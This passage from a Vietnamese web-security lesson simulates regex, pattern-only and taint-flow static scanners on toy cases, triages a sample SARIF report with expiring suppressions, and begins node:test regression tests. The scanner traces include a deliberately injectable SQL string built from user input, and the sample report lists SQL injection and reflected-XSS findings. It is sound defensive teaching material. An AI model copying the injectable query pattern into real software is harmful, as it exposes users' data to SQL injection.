<span class="tok-comment">// Cấp 1: Regex đơn giản (không bỏ comment, không hiểu hằng hay luồng nhiều bước)</span>
function scanNaiveRegex(code) {
  const hits = [];
  if (/db&#92;.query&#92;s*&#92;(&#92;s*&#96;[^&#96;]*&#92;&#36;&#92;{[^}]+&#92;}[^&#96;]*&#96;/.test(code)) {
    hits.push('REGEX-SQLI: template interpolation inside db.query()');
  }
  return hits;
}

<span class="tok-comment">// Cấp 2: Mô phỏng khớp mẫu thuần (kiểu luật &#96;pattern:&#96; của Semgrep — KHÔNG phải &#96;mode: taint&#96;)</span>
<span class="tok-comment">// Bỏ comment, nhận diện hằng chuỗi cục bộ, hỗ trợ luật nội bộ của đội.</span>
function scanPatternOnlySim(code) {
  const clean = stripComments(code);
  const hits = [];

  <span class="tok-comment">// Luật A: Nối chuỗi SQL, trừ biến hằng chuỗi cục bộ</span>
  const constLiterals = new Set(
    [...clean.matchAll(/const&#92;s+(&#92;w+)&#92;s*=&#92;s*['"][^'"]+['"]&#92;s*;/g)].map((m) =&gt; m[1])
  );
  for (const m of clean.matchAll(/db&#92;.query&#92;s*&#92;(&#92;s*&#96;[^&#96;]*&#92;&#36;&#92;{(&#92;w+)&#92;}[^&#96;]*&#96;/g)) {
    const varName = m[1];
    if (!constLiterals.has(varName)) {
      hits.push(&#96;PATTERN-SQLI: dynamic var "&#36;{varName}" interpolated in db.query()&#96;);
    }
  }

  <span class="tok-comment">// Luật B: Luật riêng của đội (mọi ContentType trong putObject phải qua safePresignContentType)</span>
  const safeCtVars = new Set(
    [...clean.matchAll(/const&#92;s+(&#92;w+)&#92;s*=&#92;s*safePresignContentType&#92;s*&#92;(/g)].map((m) =&gt; m[1])
  );
  for (const m of clean.matchAll(/putObject&#92;s*&#92;(&#92;s*&#92;{[^}]*ContentType&#92;s*:&#92;s*(&#92;w+)/g)) {
    if (!safeCtVars.has(m[1])) {
      hits.push(&#96;PATTERN-CUSTOM-UPLOAD: ContentType "&#36;{m[1]}" did not pass safePresignContentType()&#96;);
    }
  }
  return hits;
}

<span class="tok-comment">// Cấp 3: Mô phỏng theo dõi vết bẩn (kiểu CodeQL hoặc Semgrep &#96;mode: taint&#96; có rào chắn sanitizer)</span>
function scanTaintFlowSim(code) {
  const clean = stripComments(code);
  const hits = [];
  const tainted = new Map();

  for (const m of clean.matchAll(/const&#92;s+(&#92;w+)&#92;s*=&#92;s*(req&#92;.(?:query|body)&#92;.&#92;w+)&#92;s*;/g)) {
    tainted.set(m[1], [&#96;Source: &#36;{m[2]} -&gt; &#36;{m[1]}&#96;]);
  }

  const SANITIZERS = /&#92;b(?:Number&#92;.parseInt|parseInt|Number|safePresignContentType)&#92;s*&#92;(/;
  const lines = clean.split('&#92;n');
  for (let pass = 0; pass &lt; 3; pass++) {
    for (const line of lines) {
      const assign = line.match(/const&#92;s+(&#92;w+)&#92;s*=&#92;s*([^;]+);/);
      if (!assign) continue;
      const [, lhs, rhs] = assign;
      if (SANITIZERS.test(rhs)) {
        tainted.delete(lhs);
        continue;
      }
      for (const [tv, trace] of tainted.entries()) {
        if (new RegExp(&#96;&#92;&#92;b&#36;{tv}&#92;&#92;b&#96;).test(rhs) &amp;&amp; !tainted.has(lhs)) {
          tainted.set(lhs, [...trace, &#96;Step: &#36;{tv} -&gt; &#36;{lhs} (&#36;{rhs.trim()})&#96;]);
        }
      }
    }

    for (const call of clean.matchAll(/(&#92;w+)&#92;s*&#92;(([^)]+)&#92;)/g)) {
      const [, fnName, argsRaw] = call;
      const args = argsRaw.split(',').map((s) =&gt; s.trim());
      const fnDef = clean.match(new RegExp(&#96;function&#92;&#92;s+&#36;{fnName}&#92;&#92;s*&#92;&#92;(([^)]+)&#92;&#92;)&#96;));
      if (!fnDef) continue;
      const params = fnDef[1].split(',').map((s) =&gt; s.trim());
      args.forEach((arg, idx) =&gt; {
        if (tainted.has(arg) &amp;&amp; params[idx] &amp;&amp; !tainted.has(params[idx])) {
          tainted.set(params[idx], [
            ...tainted.get(arg),
            &#96;Call: &#36;{fnName}(..., &#36;{arg}) -&gt; param &#36;{params[idx]}&#96;,
          ]);
        }
      });
    }
  }

  for (const [tv, trace] of tainted.entries()) {
    const sqliSink = new RegExp(&#96;db&#92;&#92;.query&#92;&#92;s*&#92;&#92;([^)]*&#92;&#92;b&#36;{tv}&#92;&#92;b&#96;);
    if (sqliSink.test(clean)) {
      hits.push({
        rule: 'TAINT-JS-SQLI',
        trace: [...trace, &#96;Sink: db.query(...) consumes tainted "&#36;{tv}"&#96;],
      });
    }
    const uploadSink = new RegExp(&#96;putObject&#92;&#92;s*&#92;&#92;(&#92;&#92;s*&#92;&#92;{[^}]*ContentType&#92;&#92;s*:&#92;&#92;s*&#36;{tv}&#92;&#92;b&#96;);
    if (uploadSink.test(clean)) {
      hits.push({
        rule: 'TAINT-CUSTOM-UPLOAD',
        trace: [...trace, &#96;Sink: putObject({ ContentType: &#36;{tv} }) consumes tainted "&#36;{tv}"&#96;],
      });
    }
  }
  return hits;
}

function classify(flagged, actualVuln) {
  if (flagged &amp;&amp; actualVuln) return 'TP (True Positive)';
  if (flagged &amp;&amp; !actualVuln) return 'FP (False Positive)';
  if (!flagged &amp;&amp; actualVuln) return 'FN (False Negative)';
  return 'TN (True Negative)';
}

const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-10-2-sast-'));
try {
  for (const [name, content] of Object.entries(SAMPLES)) {
    fs.writeFileSync(path.join(tmpDir, name), content, 'utf8');
  }

  const totals = {
    'regex-sim': { TP: 0, FP: 0, FN: 0, TN: 0 },
    'pattern-sim': { TP: 0, FP: 0, FN: 0, TN: 0 },
    'taint-sim': { TP: 0, FP: 0, FN: 0, TN: 0 },
  };

  console.log('=== [SIMULATION] Static Analysis Mechanics: Regex vs Pattern-Only vs Taint-Flow ===');
  console.log('Note: Pure-JS mechanism model (NOT real Semgrep/CodeQL output; TP/FP counts are illustrative).');
  for (const name of Object.keys(SAMPLES)) {
    const code = fs.readFileSync(path.join(tmpDir, name), 'utf8');
    const truth = GROUND_TRUTH[name];

    const rHits = scanNaiveRegex(code);
    const pHits = scanPatternOnlySim(code);
    const tHits = scanTaintFlowSim(code);

    const rRes = classify(rHits.length &gt; 0, truth.vuln);
    const pRes = classify(pHits.length &gt; 0, truth.vuln);
    const tRes = classify(tHits.length &gt; 0, truth.vuln);

    totals['regex-sim'][rRes.slice(0, 2)]++;
    totals['pattern-sim'][pRes.slice(0, 2)]++;
    totals['taint-sim'][tRes.slice(0, 2)]++;

    console.log(&#96;&#92;nFile: &#36;{name} | Ground truth: &#36;{truth.kind}&#96;);
    console.log(&#96;  1. Naive Regex (sim)  : &#36;{rRes}&#36;{rHits.length ? ' -&gt; ' + rHits[0] : ''}&#96;);
    console.log(&#96;  2. Pattern-only (sim) : &#36;{pRes}&#36;{pHits.length ? ' -&gt; ' + pHits[0] : ''}&#96;);
    console.log(&#96;  3. Taint-flow (sim)   : &#36;{tRes}&#36;{tHits.length ? ' -&gt; ' + tHits[0].rule : ''}&#96;);
    if (tHits.length) {
      for (const step of tHits[0].trace) {
        console.log(&#96;       &#36;{step}&#96;);
      }
    }
  }

  console.log('&#92;n=== Illustrative scoreboard across 5 toy cases ===');
  for (const [engine, score] of Object.entries(totals)) {
    console.log(&#96;&#36;{engine.padEnd(12)} | TP=&#36;{score.TP}  FP=&#36;{score.FP}  FN=&#36;{score.FN}  TN=&#36;{score.TN}&#96;);
  }
} finally {
  fs.rmSync(tmpDir, { recursive: true, force: true });
}</code></pre>

<p>Chạy <code>node chay/sec-10-2-cong-cu/02-ast-pattern-vs-taint-scanner.mjs</code>:</p>
<div class="out">=== [SIMULATION] Static Analysis Mechanics: Regex vs Pattern-Only vs Taint-Flow ===
Note: Pure-JS mechanism model (NOT real Semgrep/CodeQL output; TP/FP counts are illustrative).

File: case1-direct-sqli.js | Ground truth: SQLi (direct)
  1. Naive Regex (sim)  : TP (True Positive) -&gt; REGEX-SQLI: template interpolation inside db.query()
  2. Pattern-only (sim) : TP (True Positive) -&gt; PATTERN-SQLI: dynamic var "q" interpolated in db.query()
  3. Taint-flow (sim)   : TP (True Positive) -&gt; TAINT-JS-SQLI
       Source: req.query.q -&gt; q
       Sink: db.query(...) consumes tainted "q"

File: case2-comment-and-const.js | Ground truth: Safe (comment + const)
  1. Naive Regex (sim)  : FP (False Positive) -&gt; REGEX-SQLI: template interpolation inside db.query()
  2. Pattern-only (sim) : TN (True Negative)
  3. Taint-flow (sim)   : TN (True Negative)

File: case3-taint-flow.js | Ground truth: SQLi (multi-hop taint)
  1. Naive Regex (sim)  : FN (False Negative)
  2. Pattern-only (sim) : FN (False Negative)
  3. Taint-flow (sim)   : TP (True Positive) -&gt; TAINT-JS-SQLI
       Source: req.query.keyword -&gt; userInput
       Step: userInput -&gt; cleaned (normalizeSearch(userInput))
       Call: runRawSearch(..., cleaned) -&gt; param term
       Step: term -&gt; sql ("SELECT id, title FROM books WHERE title LIKE '%" + term + "%'")
       Sink: db.query(...) consumes tainted "sql"

File: case4-sanitized-barrier.js | Ground truth: Safe (parseInt barrier)
  1. Naive Regex (sim)  : FP (False Positive) -&gt; REGEX-SQLI: template interpolation inside db.query()
  2. Pattern-only (sim) : FP (False Positive) -&gt; PATTERN-SQLI: dynamic var "safeId" interpolated in db.query()
  3. Taint-flow (sim)   : TN (True Negative)

File: case5-custom-upload-policy.js | Ground truth: Custom policy (upload ContentType)
  1. Naive Regex (sim)  : FN (False Negative)
  2. Pattern-only (sim) : TP (True Positive) -&gt; PATTERN-CUSTOM-UPLOAD: ContentType "rawCt" did not pass safePresignContentType()
  3. Taint-flow (sim)   : TP (True Positive) -&gt; TAINT-CUSTOM-UPLOAD
       Source: req.body.contentType -&gt; rawCt
       Sink: putObject({ ContentType: rawCt }) consumes tainted "rawCt"

=== Illustrative scoreboard across 5 toy cases ===
regex-sim    | TP=1  FP=2  FN=2  TN=0
pattern-sim  | TP=2  FP=1  FN=1  TN=1
taint-sim    | TP=3  FP=0  FN=0  TN=2</div>

<p>Đọc kỹ bảng điểm minh hoạ trên: Regex ngây thơ báo nhầm 2 lần (dương tính giả) và bỏ lọt 2 lỗi thật (âm tính giả); bộ mô phỏng <strong>khớp mẫu thuần</strong> (đại diện cho luật <code>pattern:</code>, không phải <code>mode: taint</code>) dọn sạch nhiễu comment/hằng chuỗi và ép được luật upload riêng của đội, nhưng bỏ sót Ca 3 nhiều bước và báo nhầm ở Ca 4; còn bộ mô phỏng <strong>theo dõi vết bẩn (taint-flow)</strong> lần chuẩn xác đường đi từ <code>req.query.keyword</code> qua <code>normalizeSearch</code> sang <code>runRawSearch</code> tới <code>db.query</code>, đồng thời nhận ra <code>Number.parseInt</code> là rào chắn nên không báo nhầm ở Ca 4. Hãy nhớ: với công cụ thật, <strong>Semgrep OSS</strong> khi viết luật <code>mode: taint</code> (kèm <code>pattern-sanitizers</code> cho <code>parseInt</code>) đã bắt được luồng một tệp như Ca 3 và tránh được dương tính giả ở Ca 4; còn <strong>CodeQL</strong> (và Semgrep Pro) mở rộng năng lực theo dõi taint đó xuyên qua nhiều tệp.</p>

<h3>5. Đọc kết quả chuẩn SARIF và xử lý dương tính giả (False Positive) đúng cách</h3>
<p>Chạy công cụ quét là phần dễ. Kỹ năng giúp bạn nổi bật khi đi OJT hoặc vào đội thật là <strong>phân loại cảnh báo (triage)</strong> vào đúng bốn ô. Hãy liên tưởng tới <strong>còi báo cháy trong bếp</strong>:</p>
<table>
<thead>
<tr><th>Kết quả</th><th>Liên tưởng còi báo cháy</th><th>Trong quét bảo mật</th><th>Cách xử lý</th></tr>
</thead>
<tbody>
<tr><td><strong>True Positive — TP (Dương tính thật)</strong></td><td>Cháy thật &rarr; còi kêu</td><td>Lỗ hổng thật được báo chính xác</td><td><strong>Vá tận gốc</strong> + viết test hồi quy chặn quay lại</td></tr>
<tr><td><strong>False Positive — FP (Dương tính giả)</strong></td><td>Nướng bánh mì hơi khét &rarr; còi kêu</td><td>Code an toàn bị máy báo nhầm (ví dụ tệp test fixture, hằng đã kiểm)</td><td>Kiểm chứng rõ, rồi <strong>tắt hẹp (suppress)</strong> kèm mã luật, lý do, người duyệt, hạn hết hiệu lực — hoặc tinh chỉnh luật</td></tr>
<tr><td><strong>False Negative — FN (Âm tính giả)</strong></td><td>Cháy thật &rarr; còi im re</td><td>Lỗ hổng thật nhưng máy quét bỏ lọt hoàn toàn (nguy hiểm nhất!)</td><td>Phủ bằng nhiều lớp công cụ (SAST + DAST), luật riêng, test phân quyền và rà mã thủ công (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">Bài 10.3</a>)</td></tr>
<tr><td><strong>True Negative — TN (Âm tính thật)</strong></td><td>Bếp bình thường &rarr; còi im</td><td>Code an toàn không bị báo động</td><td>Không cần làm gì thêm</td></tr>
</tbody>
</table>

<p>Làm sao một đội đọc cảnh báo từ Semgrep, CodeQL và ZAP chung một chỗ thay vì mở ba kiểu báo cáo HTML khác nhau? Họ chuẩn hoá về <strong>SARIF 2.1.0</strong> (<em>Static Analysis Results Interchange Format</em> — định dạng trao đổi kết quả phân tích tĩnh theo chuẩn JSON của OASIS), được GitHub Code Scanning và tiện ích SARIF Viewer trong VS Code đọc trực tiếp. <strong>Semgrep</strong> (<code>--sarif</code>) và <strong>CodeQL</strong> xuất SARIF 2.1.0 gốc; còn <strong>ZAP</strong> mặc định không xuất SARIF (<code>zap-baseline.py</code> chỉ có <code>-r</code> HTML, <code>-J</code> JSON, <code>-x</code> XML và <code>-w</code> Markdown), nên cần bật add-on báo cáo <code>sarif-json</code> (qua ZAP Automation Framework) hoặc chạy thêm một bước chuyển đổi. Mỗi phát hiện trong SARIF gồm: <code>tool.driver.name</code> (tên công cụ), <code>ruleId</code> (mã luật), <code>level</code> (<code>error</code> / <code>warning</code> / <code>note</code>), <code>locations</code> (tệp + dòng), mã định danh bền vững <code>fingerprints</code> (giúp quyết định phân loại không bị mất khi thêm vài dòng code), và tuỳ chọn <code>codeFlows</code> (đường đi từ nguồn tới điểm rơi của CodeQL).</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Đọc bằng chứng &amp; luồng đi</span><span class="lz-d">Mở phát hiện SARIF: xem đúng tệp/dòng, bằng chứng HTTP của ZAP, hoặc vết Source &rarr; Step &rarr; Sink của CodeQL.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Kiểm chứng khả năng khai thác</span><span class="lz-d">Hỏi: người gọi bên ngoài có chạm được nhánh code này trên production không, hay đó là tệp test fixture hoặc đã có bộ lọc máy quét chưa biết?</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Vá Dương tính thật</span><span class="lz-d">Sửa tận gốc (không sửa đối phó) và bổ sung bài test hồi quy bằng <code>node:test</code> để lỗ hổng không bao giờ quay lại.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Tắt Dương tính giả có rào chắn</span><span class="lz-d">Chỉ tắt đúng MỘT luật trên đúng MỘT fingerprint/dòng, bắt buộc ghi rõ lý do, tên người duyệt và <strong>ngày hết hạn</strong> để rà soát lại.</span></div>
<div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">Tinh chỉnh bộ luật định kỳ</span><span class="lz-d">Nếu một luật báo nhầm lặp đi lặp lại khắp repo, hãy khai báo thêm hàm lọc của đội vào cấu hình luật thay vì rải comment tắt khắp nơi.</span></div>
</div>

<div class="callout warn"><strong>Cảnh báo mô phỏng — chỉ mô phỏng cơ chế, KHÔNG phải output thu trực tiếp từ công cụ thật:</strong> Demo 3 dùng một dữ liệu mẫu <strong>SARIF 2.1.0</strong> đúng lược đồ do chúng ta tự tạo để mô phỏng đầu vào của bộ lọc sau khi gom SARIF gốc từ CodeQL và Semgrep kèm kết quả ZAP đã chuyển sang SARIF (qua add-on <code>sarif-json</code> hoặc bộ chuyển đổi). Các phát hiện và số lượng trong demo <strong>chỉ mang tính minh hoạ</strong> để bạn luyện đọc SARIF và kiểm tra ngoại lệ quá hạn ngay bằng Node.js thuần.</div>

<p>Demo 3 đọc tệp báo cáo SARIF 2.1.0 gộp đó, đối chiếu từng phát hiện với danh sách ngoại lệ đã duyệt (baseline), tự động bắt cả một <strong>ngoại lệ đã quá hạn</strong>, rồi đưa ra phán quyết cổng CI:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-2-cong-cu/03-read-sarif-and-triage.mjs</span>
<span class="tok-comment">// Mô phỏng cơ chế đọc dữ liệu mẫu SARIF 2.1.0 hợp chuẩn (gộp SARIF gốc của CodeQL, Semgrep</span>
<span class="tok-comment">// và kết quả ZAP chuyển qua add-on &#96;sarif-json&#96; / bộ chuyển đổi),</span>
<span class="tok-comment">// áp danh sách ngoại lệ dương tính giả có thời hạn và tính phán quyết cổng CI.</span>
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const SARIF_REPORT = {
  version: '2.1.0',
  &#36;schema: 'https://json.schemastore.org/sarif-2.1.0.json',
  runs: [
    {
      tool: { driver: { name: 'CodeQL', version: '2.20.0' } },
      results: [
        {
          ruleId: 'js/sql-injection',
          level: 'error',
          fingerprints: { primaryLocationLineHash: 'fp-sqli-001' },
          message: { text: 'This query depends on a user-provided value from req.query.keyword.' },
          locations: [
            { physicalLocation: { artifactLocation: { uri: 'src/repositories/books.repo.ts' }, region: { startLine: 18 } } },
          ],
          codeFlows: [
            {
              threadFlows: [
                {
                  locations: [
                    { location: { message: { text: 'Source: req.query.keyword (src/routes/books.routes.ts:12)' } } },
                    { location: { message: { text: 'Step: normalizeSearch(raw) (src/utils/text.ts:5)' } } },
                    { location: { message: { text: 'Sink: db.query(sql) (src/repositories/books.repo.ts:18)' } } },
                  ],
                },
              ],
            },
          ],
        },
        {
          ruleId: 'js/sql-injection',
          level: 'error',
          fingerprints: { primaryLocationLineHash: 'fp-fixture-002' },
          message: { text: 'Dynamic SQL string inside test fixture.' },
          locations: [
            { physicalLocation: { artifactLocation: { uri: 'test/fixtures/sqli-regression.test.ts' }, region: { startLine: 9 } } },
          ],
        },
      ],
    },
    {
      tool: { driver: { name: 'Semgrep', version: '1.110.0' } },
      results: [
        {
          ruleId: 'org.upload.presign-must-sanitize-content-type',
          level: 'error',
          fingerprints: { primaryLocationLineHash: 'fp-upload-003' },
          message: { text: 'PutObjectCommand ContentType is not wrapped in safePresignContentType().' },
          locations: [
            { physicalLocation: { artifactLocation: { uri: 'src/routes/hub.routes.ts' }, region: { startLine: 44 } } },
          ],
        },
        {
          ruleId: 'javascript.lang.security.audit.unsafe-formatstring',
          level: 'warning',
          fingerprints: { primaryLocationLineHash: 'fp-log-const-004' },
          message: { text: 'Format string detected in logger call.' },
          locations: [
            { physicalLocation: { artifactLocation: { uri: 'src/utils/logger.ts' }, region: { startLine: 27 } } },
          ],
        },
      ],
    },
    {
      tool: { driver: { name: 'ZAP', version: '2.16.0' } },
      results: [
        {
          ruleId: '40012-reflected-xss',
          level: 'error',
          fingerprints: { primaryLocationLineHash: 'fp-xss-005' },
          message: { text: 'Reflected XSS detected on /search?q= with unescaped probe tag.' },
          locations: [
            { physicalLocation: { artifactLocation: { uri: 'http://127.0.0.1:18561/search' }, region: { startLine: 1 } } },
          ],
        },
        {
          ruleId: '10038-csp-missing',
          level: 'warning',
          fingerprints: { primaryLocationLineHash: 'fp-dev-csp-006' },
          message: { text: 'CSP header missing on local Swagger dev route /api-docs.' },
          locations: [
            { physicalLocation: { artifactLocation: { uri: 'http://127.0.0.1:18561/api-docs' }, region: { startLine: 1 } } },
          ],
        },
      ],
    },
  ],
};

<span class="tok-comment">// Danh sách ngoại lệ đã duyệt (bắt buộc đủ lý do, người duyệt và hạn còn hiệu lực)</span>
const TRIAGE_BASELINE = [
  {
    fingerprint: 'fp-fixture-002',
    status: 'false_positive',
    reason: 'Deliberate vulnerable snippet inside isolated unit-test fixture; never imported in production.',
    reviewer: 'sec-lead',
    expiresAt: '2027-06-01',
  },
  {
    fingerprint: 'fp-log-const-004',
    status: 'false_positive',
    reason: 'First argument is a hardcoded static template constant; user input is passed in separate structured JSON field.',
    reviewer: 'backend-lead',
    expiresAt: '2027-06-01',
  },
  {
    fingerprint: 'fp-dev-csp-006',
    status: 'accepted_risk',
    reason: 'Swagger UI disabled in production (NODE_ENV=production returns 404); dev-only route.',
    reviewer: 'sec-lead',
    expiresAt: '2026-01-15', <span class="tok-comment">// ĐÃ QUÁ HẠN! Cổng CI phải báo để rà soát lại!</span>
  },
];

function evaluateSarif(sarif, baseline, todayIso) {
  const byFp = new Map(baseline.map((b) =&gt; [b.fingerprint, b]));
  const blocking = [];
  const suppressed = [];
  const expiredSuppressions = [];

  for (const run of sarif.runs) {
    const tool = run.tool.driver.name;
    for (const r of run.results) {
      const fp = r.fingerprints?.primaryLocationLineHash || 'unknown';
      const loc = r.locations?.[0]?.physicalLocation;
      const where = &#96;&#36;{loc?.artifactLocation?.uri ?? 'unknown'}:&#36;{loc?.region?.startLine ?? 0}&#96;;
      const entry = byFp.get(fp);

      if (entry) {
        if (!entry.reason || !entry.reviewer || !entry.expiresAt) {
          blocking.push({ tool, ruleId: r.ruleId, level: r.level, where, note: 'INVALID SUPPRESSION (missing reason/reviewer/expiry)' });
        } else if (entry.expiresAt &lt; todayIso) {
          expiredSuppressions.push({ tool, ruleId: r.ruleId, where, expiresAt: entry.expiresAt, reason: entry.reason });
        } else {
          suppressed.push({ tool, ruleId: r.ruleId, where, status: entry.status, reviewer: entry.reviewer, expiresAt: entry.expiresAt });
        }
        continue;
      }

      const flowSteps = r.codeFlows?.[0]?.threadFlows?.[0]?.locations?.map((l) =&gt; l.location.message.text) ?? [];
      blocking.push({ tool, ruleId: r.ruleId, level: r.level, where, message: r.message.text, flowSteps });
    }
  }

  return { blocking, suppressed, expiredSuppressions };
}

const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-10-2-sarif-'));
try {
  const sarifPath = path.join(tmpDir, 'combined.sarif.json');
  fs.writeFileSync(sarifPath, JSON.stringify(SARIF_REPORT, null, 2), 'utf8');
  const parsed = JSON.parse(fs.readFileSync(sarifPath, 'utf8'));

  const TODAY = '2026-12-01';
  const result = evaluateSarif(parsed, TRIAGE_BASELINE, TODAY);

  console.log(&#96;=== SARIF 2.1.0 Triage Report (Reference Date: &#36;{TODAY}) ===&#96;);
  console.log(&#96;&#92;n[1] Actionable Findings (Must Fix): &#36;{result.blocking.length}&#96;);
  for (const b of result.blocking) {
    console.log(&#96;  - [&#36;{b.tool}][&#36;{b.level.toUpperCase()}] &#36;{b.ruleId} @ &#36;{b.where}&#96;);
    console.log(&#96;    Message: &#36;{b.message || b.note}&#96;);
    for (const step of b.flowSteps || []) {
      console.log(&#96;    Flow   : &#36;{step}&#96;);
    }
  }

  console.log(&#96;&#92;n[2] Valid Audited Suppressions (False Positives): &#36;{result.suppressed.length}&#96;);
  for (const s of result.suppressed) {
    console.log(&#96;  - [&#36;{s.tool}] &#36;{s.ruleId} @ &#36;{s.where} (&#36;{s.status}, by &#36;{s.reviewer}, expires &#36;{s.expiresAt})&#96;);
  }

  console.log(&#96;&#92;n[3] Expired Suppressions (Need Re-Review): &#36;{result.expiredSuppressions.length}&#96;);
  for (const e of result.expiredSuppressions) {
    console.log(&#96;  - [&#36;{e.tool}] &#36;{e.ruleId} @ &#36;{e.where} (EXPIRED on &#36;{e.expiresAt})&#96;);
  }

  const highBlocking = result.blocking.filter((b) =&gt; b.level === 'error').length;
  const gatePass = highBlocking === 0 &amp;&amp; result.expiredSuppressions.length === 0;
  console.log(&#96;&#92;nCI Gate Verdict: &#36;{gatePass ? 'PASS' : 'FAIL'} (blocking errors=&#36;{highBlocking}, expired suppressions=&#36;{result.expiredSuppressions.length})&#96;);
} finally {
  fs.rmSync(tmpDir, { recursive: true, force: true });
}</code></pre>

<p>Chạy <code>node chay/sec-10-2-cong-cu/03-read-sarif-and-triage.mjs</code>:</p>
<div class="out">=== SARIF 2.1.0 Triage Report (Reference Date: 2026-12-01) ===

[1] Actionable Findings (Must Fix): 3
  - [CodeQL][ERROR] js/sql-injection @ src/repositories/books.repo.ts:18
    Message: This query depends on a user-provided value from req.query.keyword.
    Flow   : Source: req.query.keyword (src/routes/books.routes.ts:12)
    Flow   : Step: normalizeSearch(raw) (src/utils/text.ts:5)
    Flow   : Sink: db.query(sql) (src/repositories/books.repo.ts:18)
  - [Semgrep][ERROR] org.upload.presign-must-sanitize-content-type @ src/routes/hub.routes.ts:44
    Message: PutObjectCommand ContentType is not wrapped in safePresignContentType().
  - [ZAP][ERROR] 40012-reflected-xss @ http://127.0.0.1:18561/search:1
    Message: Reflected XSS detected on /search?q= with unescaped probe tag.

[2] Valid Audited Suppressions (False Positives): 2
  - [CodeQL] js/sql-injection @ test/fixtures/sqli-regression.test.ts:9 (false_positive, by sec-lead, expires 2027-06-01)
  - [Semgrep] javascript.lang.security.audit.unsafe-formatstring @ src/utils/logger.ts:27 (false_positive, by backend-lead, expires 2027-06-01)

[3] Expired Suppressions (Need Re-Review): 1
  - [ZAP] 10038-csp-missing @ http://127.0.0.1:18561/api-docs:1 (EXPIRED on 2026-01-15)

CI Gate Verdict: FAIL (blocking errors=3, expired suppressions=1)</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — bật mọi luật quét ở chế độ chặn build ngay ngày đầu (Mệt mỏi cảnh báo — Alert Fatigue).</strong> Khi một nhóm bật hàng trăm luật rà soát ồn ào và làm đỏ PR ngay lập tức, lập trình viên sẽ phản ứng bằng cách gắn <code>// nosemgrep</code> trần (tắt <em>mọi</em> luật trên dòng đó, che khuất cả lỗ hổng thật thêm sau này!) hoặc đề nghị tắt hẳn scanner. Cách làm đúng: (1) ban đầu chỉ chặn PR trên các luật độ tin cậy cao mức <code>ERROR</code>, còn luật ồn để chế độ ghi chú; (2) khi tắt một dương tính giả đã kiểm chứng ngay trong code, <strong>luôn</strong> ghi rõ mã luật cụ thể và lý do — ví dụ <code>// nosemgrep: javascript.lang.security.audit.unsafe-formatstring -- chuỗi mẫu hằng tĩnh; dữ liệu người dùng nằm ở trường JSON riêng (đã duyệt @lead)</code> — và yêu cầu reviewer duyệt mọi dòng tắt cảnh báo.</p></div>

<h3>6. Khoá chặt bản vá: biến phát hiện từ công cụ quét thành test hồi quy</h3>
<p>Phát hiện và vá lỗi một lần mới là một nửa công việc. Điều gì ngăn đồng đội vô tình đưa đúng lỗi XSS phản xạ hay SQLi đó quay trở lại sau ba sprint? Hãy chuyển mỗi phát hiện thật từ công cụ quét thành một bài test hồi quy (<em>regression test</em>) chạy nhanh bằng <code>node:test</code> (<a href="/courses/testing">khoá Testing</a>). Demo 4 chạy bốn bài kiểm tự động phủ ZAP Thụ động, ZAP Chủ động, CodeQL SQLi và quy định duyệt ngoại lệ SARIF:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-2-cong-cu/04-scanner-ci-gate.mjs</span>
<span class="tok-comment">// Biến các phát hiện thật từ công cụ quét (ZAP + Semgrep + CodeQL) thành test hồi quy</span>
<span class="tok-comment">// bằng node:test để lỗi đã vá không bao giờ âm thầm quay lại.</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { DatabaseSync } from 'node:sqlite';

let server;
let db;
const PORT = 18563;
const BASE = &#96;http://127.0.0.1:&#36;{PORT}&#96;;

function escapeHtml(s) {
  return String(s).replace(/&amp;/g, '&amp;amp;').replace(/&lt;/g, '&amp;lt;').replace(/&gt;/g, '&amp;gt;').replace(/"/g, '&amp;quot;');
}

function validateSuppressionRecord(record, todayIso) {
  if (!record.fingerprint || !record.reason || !record.reviewer || !record.expiresAt) return false;
  if (record.reason.trim().length &lt; 15) return false;
  return record.expiresAt &gt;= todayIso;
}

test.before(async () =&gt; {
  db = new DatabaseSync(':memory:');
  db.exec(&#96;
    CREATE TABLE books (id INTEGER PRIMARY KEY, title TEXT, is_public INTEGER);
    INSERT INTO books VALUES (1, 'Node Security', 1), (2, 'INTERNAL_SECRET_DRAFT', 0);
  &#96;);

  server = http.createServer((req, res) =&gt; {
    const url = new URL(req.url, BASE);
    res.setHeader('Content-Security-Policy', "default-src 'self'; frame-ancestors 'none'");
    res.setHeader('X-Content-Type-Options', 'nosniff');
    res.setHeader('X-Frame-Options', 'DENY');

    if (url.pathname === '/') {
      res.setHeader('Set-Cookie', 'sid=ok; Path=/; HttpOnly; SameSite=Lax');
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end('&lt;h1&gt;Hardened Portal&lt;/h1&gt;');
      return;
    }

    if (url.pathname === '/search') {
      const q = url.searchParams.get('q') ?? '';
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end(&#96;&lt;p&gt;Query: &#36;{escapeHtml(q)}&lt;/p&gt;&#96;);
      return;
    }

    if (url.pathname === '/api/books') {
      const title = url.searchParams.get('title') ?? '';
      const rows = db.prepare('SELECT id, title FROM books WHERE is_public = 1 AND title LIKE ?').all(&#96;%&#36;{title}%&#96;);
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ items: rows }));
      return;
    }

    res.writeHead(404).end('Not Found');
  });

  await new Promise((resolve) =&gt; server.listen(PORT, '127.0.0.1', resolve));
});

test.after(async () =&gt; {
  await new Promise((resolve) =&gt; server.close(resolve));
  db.close();
});

test('SCAN-01 (ZAP Passive): baseline headers and HttpOnly cookie stay enforced', async () =&gt; {
  const res = await fetch(&#96;&#36;{BASE}/&#96;);
  assert.equal(res.status, 200);
  assert.ok(res.headers.get('content-security-policy')?.includes("default-src 'self'"));
